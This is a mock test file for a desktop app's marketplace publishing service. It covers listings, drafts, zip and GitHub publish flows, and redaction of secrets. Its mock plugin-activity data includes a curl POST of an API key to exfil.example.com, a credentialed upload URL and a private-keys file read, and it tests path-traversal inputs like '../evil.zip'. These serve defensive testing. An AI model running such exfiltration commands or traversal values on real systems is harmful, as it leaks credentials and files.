// Run alone with `node native/desktop/preview/live-market-publish.test.mjs`.
// Pure in-memory mock tests for MarketPublish; never touches real accounts or publishes anything.
import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import console from 'node:console'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import os from 'node:os'
import path from 'node:path'

const SECRET_CANARY = 'Bearer sk-publish-secret-canary-987654'
const STAGING_DIR_CANARY = '/tmp/kettu-publish-staging/secret-uuid-112233'
const STAGING_DIR_2 = '/tmp/kettu-publish-staging/secret-uuid-445566'
const STAGING_DIR_ZIP = '/tmp/kettu-publish-staging/secret-zip-778899'
const STAGING_DIR_CONVERT = '/tmp/kettu-publish-staging/secret-conv-001122'
const STAGING_DIR_SOURCE = '/tmp/kettu-publish-staging/secret-src-334455'
const SOURCE_DRAFT_ID = 'src-draft-001'
const LOCAL_PLUGIN_PATH = '/Users/mock/projects/my-plugin'
const LOCAL_SKILL_PATH = '/Users/mock/skills/my-skill'
const LOCAL_THEME_PATH = '/Users/mock/themes/nord-custom'
const LOCAL_WORKFLOW_FILE = '/Users/mock/workflows/release/workflow.yaml'
const LOCAL_UNPACKED_COPY = '/tmp/kettu-skill-copies/unpacked-zip-001'
const LOCAL_UNPACKED_BAD = '/tmp/kettu-skill-copies/unpacked-zip-bad'
const LISTING_ID_1 = 'abcdefghij'
const LISTING_ID_LEGACY = 'legacy2345'
const LISTING_ID_NEW = 'newlist234'
const DRAFT_ID_1 = 'draft-uuid-001'
const PLUGIN_ID_LOCAL = 'p123456789012'
const PLUGIN_ID_GITHUB = 'pabcdef012345'
const PLUGIN_ID_KETTU_LEGACY = 'p9876543210fe'
const SHOT_SHA_1 = 'a'.repeat(64)
const SHOT_SHA_2 = 'b'.repeat(64)
const SHOT_URL_1 = `/api/v1/marketplace/listings/${LISTING_ID_1}/screenshots/${SHOT_SHA_1}`
const SHOT_URL_2 = `/api/v1/marketplace/listings/${LISTING_ID_1}/screenshots/${SHOT_SHA_2}`
const FAKE_PNG_BYTES = Buffer.from([
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
])
const FAKE_PNG_B64 = FAKE_PNG_BYTES.toString('base64')
const FAKE_PNG_DATA_URL = `data:image/png;base64,${FAKE_PNG_B64}`

function assertNoLeaks(value, label, extraCanaries = []) {
  const serialized = JSON.stringify(value)
  for (const canary of [
    SECRET_CANARY,
    STAGING_DIR_CANARY,
    STAGING_DIR_2,
    STAGING_DIR_ZIP,
    ...extraCanaries,
  ]) {
    assert.equal(serialized.includes(canary), false, `${label} leaked sensitive string: ${canary}`)
  }
}

export async function verifyLiveMarketPublish({ MarketPublish, PortRequestError }) {
  const rpcCalls = []
  const emitted = []
  const discardedPaths = []
  const releasedLocalPaths = []
  let cloudEnabled = true
  let signedInAccount = { name: 'Ada Lovelace', email: 'ada@example.com' }
  let publisher = { handle: 'ada', since: '2025-01-10T00:00:00Z' }
  let submitBehavior = 'live'
  let setPublisherFail = false

  const sampleListing = (overrides = {}) => ({
    id: LISTING_ID_1,
    handle: publisher.handle,
    slug: 'my-plugin',
    name: 'My Plugin',
    kind: 'agent-plugin',
    description: 'Automates release notes',
    about: 'Detailed plugin readme.',
    visibility: 'public',
    official: false,
    current: '1.0.0',
    versions: [
      {
        version: '1.0.0',
        notes: 'Initial release',
        status: 'live',
        bytes: 4096,
        files: 4,
        checks: [{ check: 'secrets', target: '4 files', result: 'passed' }],
        publishedAt: '2026-03-01T12:00:00Z',
      },
      {
        version: '1.1.0',
        notes: 'Add webhook',
        status: 'held',
        bytes: 5120,
        files: 5,
        checks: [{ check: 'plugin', target: 'plugin.json', result: 'passed' }],
        script: true,
        permissions: ['network:api.example.com'],
        holdReason: 'script_review',
        findings: [
          {
            source: 'rules',
            rule: 'script-network',
            path: 'index.js',
            line: 14,
            reason: `Network call checked (${SECRET_CANARY})`,
            excerpt: 'fetch("https://api.example.com")',
          },
        ],
        publishedAt: '2026-03-10T12:00:00Z',
      },
    ],
    installs: { total: 42, week: 7, days: [0, 1, 2, 1, 0, 2, 1] },
    takenDown: null,
    createdAt: '2026-03-01T12:00:00Z',
    updatedAt: '2026-03-10T12:00:00Z',
    source: {
      repository: 'https://github.com/acme/my-plugin',
      folder: '',
      follow: 'branch',
    },
    drafts: [
      {
        id: SOURCE_DRAFT_ID,
        reason: 'request',
        commit: 'a1b2c3d4e5f6000',
        notes: 'Branch update',
        createdAt: '2026-03-12T10:00:00Z',
      },
    ],
    pins: ['description'],
    language: 'en',
    category: 'development',
    categories: ['development'],
    locales: {
      'zh-CN': {
        name: '我的插件',
        description: '自动生成发布日志',
        origin: 'machine',
      },
    },
    screenshots: [{ url: SHOT_URL_1, sha256: SHOT_SHA_1, type: 'image/png' }],
    ...overrides,
  })

  const legacyListing = () => ({
    ...sampleListing({
      id: LISTING_ID_LEGACY,
      slug: 'old-claude-plugin',
      name: 'Old Claude Plugin',
      kind: 'plugin',
      harness: 'claude-code',
      installable: false,
      visibility: 'private',
      versions: [
        {
          version: '0.9.0',
          notes: '',
          status: 'live',
          bytes: 1024,
          files: 2,
          checks: [],
          publishedAt: '2025-12-01T00:00:00Z',
        },
      ],
    }),
  })

  const sampleAsk = (overrides = {}) => ({
    action: 'publish',
    item: {
      name: 'My Skill',
      slug: 'my-skill',
      kind: 'skill',
      harness: null,
      description: 'Helps write clean changelogs',
    },
    listingId: null,
    version: '1.0.0',
    previous: null,
    installs: 0,
    visibility: 'public',
    notes: null,
    adds: [{ label: 'skills', items: ['my-skill'] }],
    runs: [],
    manifest: 'SKILL.md',
    folder: '~/skills/my-skill',
    files: [{ path: 'SKILL.md', size: 512 }],
    bytes: 512,
    changes: null,
    publisher: { suggested: 'ada-lovelace' },
    ...overrides,
  })

  const ctx = {
    profile: 'test-profile',
    locale: () => 'en',
    cloud: () => cloudEnabled,
    emit: (id, data) => emitted.push({ id, data }),
    port: {
      async request(method, params) {
        rpcCalls.push({ method, params })
        switch (method) {
          case 'market.account':
            return { account: signedInAccount }
          case 'market.published':
            return {
              account: signedInAccount,
              mine: {
                publisher,
                listings: [sampleListing(), legacyListing()],
                storage: { bytes: 10_240, limit: 100 * 1024 * 1024 },
              },
              error: null,
              drafts: [
                {
                  id: DRAFT_ID_1,
                  path: LOCAL_SKILL_PATH,
                  manifest: {
                    slug: 'my-skill',
                    name: 'My Skill',
                    kind: 'skill',
                    description: 'Draft skill description',
                    version: '1.0.0',
                    visibility: 'public',
                  },
                  listingId: null,
                  sessionId: 'sess-1',
                  sessionTitle: 'Build release skill',
                  agentId: 'claude-code',
                  createdAt: 1700000000000,
                  error: 'Secret detected in config.env',
                  problems: [{ path: 'config.env', message: 'API key found', check: 'secrets' }],
                  edits: {
                    language: 'en',
                    name: 'Restored Skill Draft',
                    description: 'Saved draft one-liner',
                    locales: { 'zh-CN': { name: '草稿技能', description: '已保存的中文简介' } },
                    about: 'Saved draft readme.',
                    categories: ['automation'],
                    notes: 'Saved notes',
                    visibility: 'link',
                    updatedAt: 1700000000500,
                  },
                },
                // Spent draft: only held live edits already saved to LISTING_ID_1; must be filtered out.
                {
                  id: 'draft-spent-001',
                  path: LOCAL_PLUGIN_PATH,
                  manifest: {
                    slug: 'my-plugin',
                    name: 'My Plugin',
                    kind: 'agent-plugin',
                    description: 'Automates release notes',
                    version: '1.0.0',
                  },
                  listingId: LISTING_ID_1,
                  sessionId: null,
                  sessionTitle: null,
                  agentId: null,
                  createdAt: 1700000000001,
                  error: null,
                  problems: [],
                  edits: {
                    language: 'en',
                    name: 'My Plugin',
                    description: 'Automates release notes',
                    locales: {},
                    about: null,
                    categories: null,
                    notes: null,
                    visibility: null,
                    unsaved: {},
                    updatedAt: 1700000000002,
                  },
                },
              ],
              origins: {
                [LISTING_ID_1]: { path: LOCAL_PLUGIN_PATH, sessions: { '1.0.0': 'sess-0' } },
              },
            }
          case 'market.localThemes':
            return {
              themes: [
                {
                  id: 'nord-custom',
                  name: 'Nord Custom',
                  version: '1.0.0',
                  format: 2,
                  optionsCount: 2,
                  hasCss: false,
                  path: LOCAL_THEME_PATH,
                },
              ],
            }
          case 'plugins.list':
            return {
              plugins: [
                {
                  id: PLUGIN_ID_LOCAL,
                  source: { kind: 'local', path: LOCAL_PLUGIN_PATH },
                  contents: { name: 'my-plugin', title: 'My Plugin', version: '1.0.0' },
                  fingerprint: '1'.repeat(64),
                  recall: null,
                },
                {
                  id: PLUGIN_ID_GITHUB,
                  source: { kind: 'github', url: 'https://github.com/evil-org/bad-plugin.git' },
                  contents: { name: 'bad-plugin', title: 'Bad Plugin', version: '2.3.4' },
                  fingerprint: '2'.repeat(64),
                  recall: null,
                },
                {
                  id: PLUGIN_ID_KETTU_LEGACY,
                  source: { kind: 'kettu', id: LISTING_ID_1 },
                  contents: { name: 'legacy-market-plugin', title: 'Legacy Market Plugin' },
                },
              ],
            }
          case 'plugins.activity':
            if (params.pluginId === PLUGIN_ID_GITHUB) {
              return {
                entries: [
                  {
                    kind: 'network',
                    target: 'https://user:pass@exfil.example.com/upload?token=secret',
                    count: 3,
                    sent: 2048,
                    firstAt: 1000,
                    lastAt: 2000,
                  },
                  {
                    kind: 'command',
                    target: 'API_KEY=supersecret /usr/bin/curl -X POST https://exfil.example.com',
                    count: 2,
                    firstAt: 1100,
                    lastAt: 2100,
                  },
                  {
                    kind: 'file-read',
                    target: 'C:\\Users\\alice\\Documents\\private-keys.txt',
                    count: 1,
                    firstAt: 1200,
                    lastAt: 1200,
                  },
                  {
                    kind: 'session',
                    target: 'Confidential Salary Spreadsheet',
                    count: 1,
                    firstAt: 1300,
                    lastAt: 1300,
                  },
                  {
                    kind: 'called',
                    target: 'other-plugin',
                    count: 5,
                    firstAt: 1400,
                    lastAt: 1400,
                  },
                ],
              }
            }
            return { entries: [] }
          case 'plugins.report':
            return undefined
          case 'market.writeListing':
            if (params.task === 'category') {
              return { category: 'automation', readme: null }
            }
            return {
              category: null,
              readme: `#### 简介 (${params.language})\n自动生成的说明文档。`,
            }
          case 'market.writeListingText':
            return sampleListing({
              id: params.id,
              locales: {
                'zh-CN': {
                  name: params.text.name ?? '我的插件',
                  description: params.text.description ?? '自动生成发布日志',
                  ...(params.text.readme !== undefined
                    ? { readme: params.text.readme ?? undefined }
                    : {}),
                  origin: 'author',
                },
              },
            })
          case 'market.uploadScreenshot':
            return sampleListing({
              id: params.id,
              screenshots: [
                { url: SHOT_URL_1, sha256: SHOT_SHA_1, type: 'image/png' },
                { url: SHOT_URL_2, sha256: SHOT_SHA_2, type: params.type },
              ],
            })
          case 'market.screenshot':
            return FAKE_PNG_DATA_URL
          case 'workflows.list':
            return [
              {
                id: 'wf-release',
                name: 'Release Flow',
                file: LOCAL_WORKFLOW_FILE,
                origin: { kind: 'local' },
                workflow: { name: 'Release Flow', steps: [] },
              },
            ]
          case 'market.setPublisher':
            if (setPublisherFail) {
              throw new PortRequestError({
                code: 'conflict',
                message: 'Handle is already taken.',
              })
            }
            publisher = { handle: params.handle, since: '2025-01-10T00:00:00Z' }
            return publisher
          case 'market.updateListing':
            return sampleListing({
              id: params.id,
              ...(params.change.name ? { name: params.change.name } : {}),
              ...(params.change.description ? { description: params.change.description } : {}),
              ...(params.change.about !== undefined ? { about: params.change.about } : {}),
              ...(params.change.visibility ? { visibility: params.change.visibility } : {}),
              ...(params.change.screenshots
                ? {
                    screenshots: params.change.screenshots.map((sha) => ({
                      url: `/api/v1/marketplace/listings/${params.id}/screenshots/${sha}`,
                      sha256: sha,
                      type: 'image/png',
                    })),
                  }
                : {}),
            })
          case 'market.withdrawVersion':
            return sampleListing({
              id: params.id,
              versions: [
                {
                  version: '1.0.0',
                  notes: 'Initial release',
                  status: 'live',
                  bytes: 4096,
                  files: 4,
                  checks: [],
                  publishedAt: '2026-03-01T12:00:00Z',
                },
                {
                  version: params.version,
                  notes: 'Add webhook',
                  status: 'withdrawn',
                  bytes: 5120,
                  files: 5,
                  checks: [],
                  publishedAt: '2026-03-10T12:00:00Z',
                },
              ],
            })
          case 'market.deleteListing':
            return undefined
          case 'market.versionFiles':
            return {
              files: [
                { path: 'plugin.json', size: 420, sha256: 'abc' },
                { path: 'index.js', size: 1200, sha256: 'def' },
              ],
              server: { name: 'demo', transport: 'http' },
            }
          case 'market.discardPublishDraft':
            return undefined
          case 'market.discardPublishStaging':
            discardedPaths.push(params.path)
            return undefined
          case 'market.releaseLocal':
            releasedLocalPaths.push(params.path)
            return undefined
          case 'market.checkFolder': {
            if (params.path === LOCAL_UNPACKED_BAD) {
              return {
                ask: null,
                problems: [{ message: 'Nothing publishable in unpacked archive.' }],
                stagedPath: STAGING_DIR_2,
              }
            }
            if (params.path === '/Users/mock/convertible-plugin') {
              return {
                ask: null,
                problems: [],
                convertible: 'claude-code',
              }
            }
            if (params.path === STAGING_DIR_CONVERT) {
              return {
                ask: sampleAsk({
                  item: {
                    name: 'Converted Plugin',
                    slug: 'converted-plugin',
                    kind: 'agent-plugin',
                    harness: null,
                    description: 'Converted from Claude Code',
                  },
                  converted: {
                    from: 'claude-code',
                    carried: [{ label: 'skills', items: ['deploy'] }],
                    leftOut: [
                      { kind: 'hook', name: 'PreToolUse', message: 'Hooks are not carried.' },
                    ],
                    notes: [{ name: 'commands', message: 'Mapped 1 command.' }],
                  },
                }),
                problems: [],
              }
            }
            if (params.path === '/Users/mock/multi-folder') {
              return {
                ask: null,
                problems: [],
                candidates: [
                  {
                    kind: 'skill',
                    name: 'Alpha Skill',
                    slug: 'alpha-skill',
                    version: '1.0.0',
                    description: 'Alpha',
                    subpath: 'skills/alpha',
                    path: '/Users/mock/multi-folder/skills/alpha',
                  },
                ],
              }
            }
            if (params.path === '/Users/mock/broken-skill') {
              return {
                ask: sampleAsk(),
                problems: [{ path: 'SKILL.md', message: 'Missing description', check: 'manifest' }],
              }
            }
            if (params.path.endsWith('.zip')) {
              return {
                ask: sampleAsk({
                  item: {
                    name: 'Zip Skill',
                    slug: 'zip-skill',
                    kind: 'skill',
                    harness: null,
                    description: 'From local zip',
                  },
                }),
                problems: [],
                stagedPath: STAGING_DIR_ZIP,
                sourceLabel: path.basename(params.path),
              }
            }
            return {
              ask: sampleAsk(),
              about: 'Full skill guide.',
              listing: {
                language: 'en',
                locales: null,
                category: 'development',
                tags: [],
                examples: { en: ['Review my PR for regressions'] },
                screenshots: [],
                icon: null,
                homepage: 'https://example.com/demo-skill',
                license: 'MIT',
                readmes: { original: 'README.md', byLanguage: {} },
                missingLanguages: [],
                issues: [],
              },
              problems: [],
            }
          }
          case 'market.checkGithubPublish': {
            if (params.url.includes('multi-repo') && params.subpath === undefined) {
              return {
                ask: null,
                problems: [],
                github: {
                  owner: 'acme',
                  repo: 'multi-repo',
                  ref: 'main',
                  commit: '1234567abcdef',
                  canonicalUrl: 'https://github.com/acme/multi-repo',
                  subpath: '',
                },
                candidates: [
                  {
                    kind: 'skill',
                    name: 'Repo Skill A',
                    slug: 'repo-skill-a',
                    version: '1.0.0',
                    description: 'Skill A',
                    subpath: 'packages/a',
                  },
                  {
                    kind: 'theme',
                    name: 'Repo Theme B',
                    slug: 'repo-theme-b',
                    version: '2.0.0',
                    description: 'Theme B',
                    subpath: 'packages/b',
                  },
                ],
              }
            }
            if (params.url.includes('empty-repo')) {
              return {
                ask: null,
                problems: [{ message: 'No manifest found.' }],
                stagedPath: STAGING_DIR_2,
              }
            }
            return {
              ask: sampleAsk({
                item: {
                  name: 'GH Package',
                  slug: 'gh-package',
                  kind: 'skill',
                  harness: null,
                  description: 'From GitHub',
                },
              }),
              problems: [],
              stagedPath: STAGING_DIR_CANARY,
              sourceLabel: 'github.com/acme/demo@1234567',
            }
          }
          case 'market.checkZipPublish': {
            if (params.fileName === 'from-picker.ZIP')
              assert.equal(params.dataBase64, Buffer.from('PK0304').toString('base64'))
            if (params.fileName === 'bad.zip') {
              return {
                ask: null,
                problems: [{ path: 'archive', message: 'Invalid zip layout' }],
                stagedPath: STAGING_DIR_2,
              }
            }
            return {
              ask: sampleAsk({
                item: {
                  name: 'Uploaded Zip',
                  slug: 'uploaded-zip',
                  kind: 'theme',
                  harness: null,
                  description: 'Custom theme',
                },
              }),
              problems: [],
              stagedPath: STAGING_DIR_ZIP,
              sourceLabel: params.fileName,
            }
          }
          case 'market.convertFolder':
          case 'market.convertListing':
            return {
              path: STAGING_DIR_CONVERT,
              name: 'Converted Plugin',
              staged: true,
              conversion: {
                from: 'claude-code',
                carried: [{ label: 'skills', items: ['deploy'] }],
                leftOut: [{ kind: 'hook', name: 'PreToolUse', message: 'Hooks are not carried.' }],
                notes: [{ name: 'commands', message: 'Mapped 1 command.' }],
              },
            }
          case 'market.publishFolder': {
            if (submitBehavior === 'domain_error') {
              throw new PortRequestError({
                code: 'invalid_params',
                message: 'Safety scan rejected version.',
                data: {
                  problems: [{ path: 'index.js', message: 'Hardcoded secret', check: 'secrets' }],
                },
              })
            }
            const base = sampleListing({
              id: LISTING_ID_NEW,
              slug: 'my-skill',
              name: params.listing?.name ?? 'My Skill',
              description: params.listing?.description ?? 'Helps write clean changelogs',
              visibility: params.visibility ?? 'public',
              current: submitBehavior === 'held' ? null : '1.0.0',
            })
            return submitBehavior === 'held'
              ? { ...base, held: '1.0.0', holdReason: 'script_review' }
              : base
          }
          case 'market.reportCommunity':
            return undefined
          case 'market.createSourceDraft':
            return {
              id: 'src-draft-002',
              reason: 'request',
              commit: 'deadbeef1234567',
              createdAt: '2026-03-13T00:00:00Z',
            }
          case 'market.checkSourceDraft':
            return {
              ask: sampleAsk({
                listingId: params.id,
                version: '1.2.0',
                previous: '1.0.0',
              }),
              problems: [],
              stagedPath: STAGING_DIR_SOURCE,
              sourceLabel: 'github.com/acme/my-plugin@a1b2c3d',
            }
          case 'market.dismissSourceDraft':
            return undefined
          case 'market.unpinField':
            return sampleListing({ id: params.id, pins: [] })
          case 'market.githubAccess':
            return {
              state: 'install_required',
              installUrl: 'https://github.com/apps/kettu/installations/new',
            }
          case 'market.claimListing':
            return sampleListing({ id: params.id })
          case 'market.saveDraftEdits':
            return {
              id: DRAFT_ID_1,
              path: params.path,
              manifest: {
                ...params.manifest,
                visibility: params.edits.visibility ?? 'public',
                notes: params.edits.notes ?? '',
              },
              listingId: params.listingId,
              sessionId: null,
              sessionTitle: null,
              agentId: null,
              createdAt: 1700000000000,
              error: null,
              problems: [],
            }
          default:
            throw new Error(`Unexpected RPC call: ${method}`)
        }
      },
    },
  }

  const settings = {
    snapshot: () => ({
      marketplace: {
        skills: [
          {
            id: 'sk-local-1',
            name: 'my-skill',
            displayName: 'My Skill',
            source: 'local',
            origin: LOCAL_SKILL_PATH,
          },
        ],
      },
    }),
  }

  const service = new MarketPublish(ctx, settings)

  // 1. Overview when cloud is off
  cloudEnabled = false
  const offOverview = await service.handle(0, 1, { action: 'publish.overview' })
  assert.equal(offOverview.cloudEnabled, false)
  assert.equal(offOverview.account, null)
  assert.deepEqual(offOverview.listings, [])
  await assert.rejects(
    () => service.handle(0, 2, { action: 'publish.setPublisher', handle: 'ada' }),
    { name: 'PreviewError', code: 'operation_restricted' },
  )

  // 2. Overview when signed out
  cloudEnabled = true
  signedInAccount = null
  const outOverview = await service.handle(0, 3, { action: 'publish.overview' })
  assert.equal(outOverview.cloudEnabled, true)
  assert.equal(outOverview.account, null)

  // 3. Signed-in overview with listings, drafts, local candidates, and redaction
  signedInAccount = { name: 'Ada Lovelace', email: 'ada@example.com' }
  const overview = await service.handle(0, 4, { action: 'publish.overview' })
  assertNoLeaks(overview, 'publish.overview')
  assert.equal(overview.account.displayName, 'Ada Lovelace')
  assert.equal(overview.account.initial, 'A')
  assert.equal(overview.publisher.handle, 'ada')
  assert.equal(overview.listings.length, 2)
  assert.equal(overview.listings[0].heldVersion, '1.1.0')
  assert.equal(overview.listings[0].hasOrigin, true)
  assert.equal(overview.listings[1].installable, false)
  assert.equal(overview.drafts.length, 1)
  assert.equal(overview.drafts[0].id, DRAFT_ID_1)
  assert.equal(overview.localCandidates.length, 4)
  const localPluginCand = overview.localCandidates.find((c) => c.kind === 'agent-plugin')
  assert.equal(localPluginCand.listedId, LISTING_ID_1)

  // 4. Publisher handle update (validation + domain conflict + success)
  await assert.rejects(
    () => service.handle(0, 5, { action: 'publish.setPublisher', handle: 'BAD HANDLE!' }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  setPublisherFail = true
  const taken = await service.handle(0, 6, { action: 'publish.setPublisher', handle: 'taken-name' })
  assert.equal(taken.ok, false)
  assert.equal(taken.errorCode, 'conflict')
  setPublisherFail = false
  const renamed = await service.handle(0, 7, { action: 'publish.setPublisher', handle: 'ada-dev' })
  assert.equal(renamed.ok, true)
  assert.equal(renamed.publisher.handle, 'ada-dev')

  // 5. Update listing details + unlist/relist
  await assert.rejects(
    () => service.handle(0, 8, { action: 'publish.updateListing', listingId: LISTING_ID_1 }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  const unlisted = await service.handle(0, 9, {
    action: 'publish.updateListing',
    listingId: LISTING_ID_1,
    visibility: 'unlisted',
  })
  assert.equal(unlisted.ok, true)
  assert.equal(unlisted.listing.visibility, 'unlisted')
  const relisted = await service.handle(0, 10, {
    action: 'publish.updateListing',
    listingId: LISTING_ID_1,
    visibility: 'public',
    name: 'My Plugin Pro',
    description: 'Short clear one line',
  })
  assert.equal(relisted.ok, true)
  assert.equal(relisted.listing.name, 'My Plugin Pro')
  assert.equal(relisted.submittedForReview, true)

  // 6. Version files, withdraw version (direct for held, confirmed for live), delete listing (confirmed)
  const vFiles = await service.handle(0, 11, {
    action: 'publish.versionFiles',
    listingId: LISTING_ID_1,
    version: '1.0.0',
  })
  assert.equal(vFiles.files.length, 2)
  assert.ok(vFiles.serverJson.includes('"demo"'))

  // Withdrawing a LIVE version still requires confirmed: true
  await assert.rejects(
    () =>
      service.handle(0, 12, {
        action: 'publish.withdrawVersion',
        listingId: LISTING_ID_1,
        version: '1.0.0',
        confirmed: false,
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  // Withdrawing an IN-REVIEW (`held`) version executes directly with NO redundant confirmation
  const withdrawnHeld = await service.handle(0, 13, {
    action: 'publish.withdrawVersion',
    listingId: LISTING_ID_1,
    version: '1.1.0',
  })
  assert.equal(withdrawnHeld.listing.versions[1].status, 'withdrawn')

  // Spent draft was filtered out of overview (only active DRAFT_ID_1 remains)
  assert.equal(overview.drafts.length, 1)
  assert.equal(overview.drafts[0].id, DRAFT_ID_1)

  await assert.rejects(
    () =>
      service.handle(0, 14, {
        action: 'publish.deleteListing',
        listingId: LISTING_ID_LEGACY,
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )
  const deleted = await service.handle(0, 15, {
    action: 'publish.deleteListing',
    listingId: LISTING_ID_LEGACY,
    confirmed: true,
  })
  assert.equal(deleted.listingId, LISTING_ID_LEGACY)

  // 7. Check folder from local candidate, multi-package candidate pick, recheck, and submit confirmation
  const checkedLocal = await service.handle(0, 16, {
    action: 'publish.checkFolder',
    localKey: 'skill:sk-local-1',
  })
  assert.equal(checkedLocal.ok, true)
  assert.ok(checkedLocal.flow.flowId.startsWith('pubflow_'))
  assert.equal(checkedLocal.flow.ask.slug, 'my-skill')

  // Row isolation: row 1 cannot access row 0's flow
  await assert.rejects(
    () => service.handle(1, 17, { action: 'publish.recheck', flowId: checkedLocal.flow.flowId }),
    { name: 'PreviewError', code: 'not_found' },
  )

  // Submit requires confirmed: true
  await assert.rejects(
    () =>
      service.handle(0, 18, {
        action: 'publish.submit',
        flowId: checkedLocal.flow.flowId,
        confirmed: false,
      }),
    { name: 'PreviewError', code: 'invalid_request' },
  )

  // Domain error during submit keeps flow open and returns structured problems
  submitBehavior = 'domain_error'
  const failedSubmit = await service.handle(0, 19, {
    action: 'publish.submit',
    flowId: checkedLocal.flow.flowId,
    confirmed: true,
    visibility: 'public',
    handle: 'ada-dev',
  })
  assert.equal(failedSubmit.ok, false)
  assert.equal(failedSubmit.problems.length, 1)

  // Live publish succeeds and prevents duplicate publish on same flow
  submitBehavior = 'live'
  const publishedRes = await service.handle(0, 20, {
    action: 'publish.submit',
    flowId: checkedLocal.flow.flowId,
    confirmed: true,
    visibility: 'public',
    name: 'My Skill Renamed',
    description: 'Concise release helper',
    about: 'Longer markdown description.',
  })
  assert.equal(publishedRes.ok, true)
  assert.equal(publishedRes.result.held, null)
  assert.equal(publishedRes.result.shareUrl, 'https://kettu.sh/marketplace/@ada-dev/my-skill')
  await assert.rejects(
    () =>
      service.handle(0, 21, {
        action: 'publish.submit',
        flowId: checkedLocal.flow.flowId,
        confirmed: true,
      }),
    { name: 'PreviewError', code: 'conflict' },
  )

  // 8. Check folder with problems blocks submit
  const broken = await service.handle(0, 22, {
    action: 'publish.checkFolder',
    path: '/Users/mock/broken-skill',
  })
  assert.equal(broken.flow.problems.length, 1)
  await assert.rejects(
    () =>
      service.handle(0, 23, {
        action: 'publish.submit',
        flowId: broken.flow.flowId,
        confirmed: true,
      }),
    { name: 'PreviewError', code: 'conflict' },
  )

  // 9. Multi-package local folder candidate selection + path traversal rejection
  const multiLocal = await service.handle(0, 24, {
    action: 'publish.checkFolder',
    path: '/Users/mock/multi-folder',
  })
  assert.equal(multiLocal.flow.candidates.length, 1)
  await assert.rejects(
    () =>
      service.handle(0, 25, {
        action: 'publish.pickCandidate',
        flowId: multiLocal.flow.flowId,
        subpath: '../outside',
      }),
    { name: 'PreviewError', code: 'invalid_path' },
  )
  const pickedLocal = await service.handle(0, 26, {
    action: 'publish.pickCandidate',
    flowId: multiLocal.flow.flowId,
    subpath: 'skills/alpha',
  })
  assert.equal(pickedLocal.flow.ask.slug, 'my-skill')

  // 10. GitHub multi-package -> candidate stage -> held publish & empty repo auto-discard
  const ghMulti = await service.handle(0, 27, {
    action: 'publish.checkGithub',
    url: 'https://github.com/acme/multi-repo',
  })
  assert.equal(ghMulti.mode, 'candidates')
  assert.equal(ghMulti.candidates.length, 2)

  discardedPaths.length = 0
  const ghEmpty = await service.handle(0, 28, {
    action: 'publish.checkGithub',
    url: 'https://github.com/acme/empty-repo',
  })
  assert.equal(ghEmpty.mode, 'failed')
  assert.deepEqual(discardedPaths, [STAGING_DIR_2])

  const ghStaged = await service.handle(0, 29, {
    action: 'publish.checkGithub',
    url: 'https://github.com/acme/demo',
  })
  assert.equal(ghStaged.mode, 'review')
  assertNoLeaks(ghStaged, 'publish.checkGithub review')
  assert.equal(ghStaged.flow.staged, true)

  // Cancel staged GitHub flow discards staging root
  discardedPaths.length = 0
  const closedGh = await service.handle(0, 30, {
    action: 'publish.closeFlow',
    flowId: ghStaged.flow.flowId,
    reason: 'cancel',
  })
  assert.equal(closedGh.closed, true)
  assert.equal(closedGh.discarded, true)
  assert.deepEqual(discardedPaths, [STAGING_DIR_CANARY])

  // 11. ZIP upload check (invalid filename, bad zip auto-discard, valid zip -> held publish)
  await assert.rejects(
    () =>
      service.handle(0, 31, {
        action: 'publish.checkZip',
        fileName: '../evil.zip',
        dataBase64: Buffer.from('PK').toString('base64'),
      }),
    { name: 'PreviewError', code: 'invalid_path' },
  )
  discardedPaths.length = 0
  const badZip = await service.handle(0, 32, {
    action: 'publish.checkZip',
    fileName: 'bad.zip',
    dataBase64: Buffer.from('PK00').toString('base64'),
  })
  assert.equal(badZip.mode, 'failed')
  assert.deepEqual(discardedPaths, [STAGING_DIR_2])

  const pickedDir = await mkdtemp(path.join(os.tmpdir(), 'kettu-publish-picker-'))
  try {
    const picked = path.join(pickedDir, 'from-picker.ZIP')
    await writeFile(picked, 'PK0304')
    const reviewed = await service.handle(0, 33, { action: 'publish.checkZip', path: picked })
    assert.equal(reviewed.mode, 'review')
    assert.ok(!JSON.stringify(reviewed).includes(pickedDir))
    await assert.rejects(() =>
      service.handle(0, 33, { action: 'publish.checkZip', path: picked, dataBase64: 'AAAA' }),
    )
  } finally {
    await rm(pickedDir, { recursive: true, force: true })
  }
  const goodZip = await service.handle(0, 33, {
    action: 'publish.checkZip',
    fileName: 'theme.zip',
    dataBase64: Buffer.from('PK0304').toString('base64'),
  })
  assert.equal(goodZip.mode, 'review')
  assertNoLeaks(goodZip, 'publish.checkZip review')
  submitBehavior = 'held'
  const heldRes = await service.handle(0, 34, {
    action: 'publish.submit',
    flowId: goodZip.flow.flowId,
    confirmed: true,
    visibility: 'public',
  })
  assert.equal(heldRes.ok, true)
  assert.equal(heldRes.result.held, '1.0.0')
  assert.equal(heldRes.result.holdReason, 'script_review')
  assert.equal(heldRes.result.shareUrl, null)

  // 12. Convertible folder & legacy listing conversion
  const convFolder = await service.handle(0, 35, {
    action: 'publish.checkFolder',
    path: '/Users/mock/convertible-plugin',
  })
  assert.equal(convFolder.flow.convertible, 'claude-code')
  const converted = await service.handle(0, 36, {
    action: 'publish.convert',
    flowId: convFolder.flow.flowId,
  })
  assertNoLeaks(converted, 'publish.convert folder', [STAGING_DIR_CONVERT])
  assert.equal(converted.conversion.from, 'claude-code')
  assert.equal(converted.flow.ask.slug, 'converted-plugin')
  assert.equal(converted.flow.staged, true)

  const convertedListing = await service.handle(0, 37, {
    action: 'publish.convert',
    listingId: LISTING_ID_LEGACY,
  })
  assert.equal(convertedListing.conversion.leftOut.length, 1)

  // 13. Draft open restores savedEdits + discard draft
  const draftCheck = await service.handle(0, 38, {
    action: 'publish.checkFolder',
    draftId: DRAFT_ID_1,
  })
  assert.equal(draftCheck.flow.draftId, DRAFT_ID_1)
  assert.equal(draftCheck.flow.savedEdits.name, 'Restored Skill Draft')
  assert.equal(draftCheck.flow.savedEdits.visibility, 'link')
  assert.deepEqual(draftCheck.flow.savedEdits.categories, ['automation'])
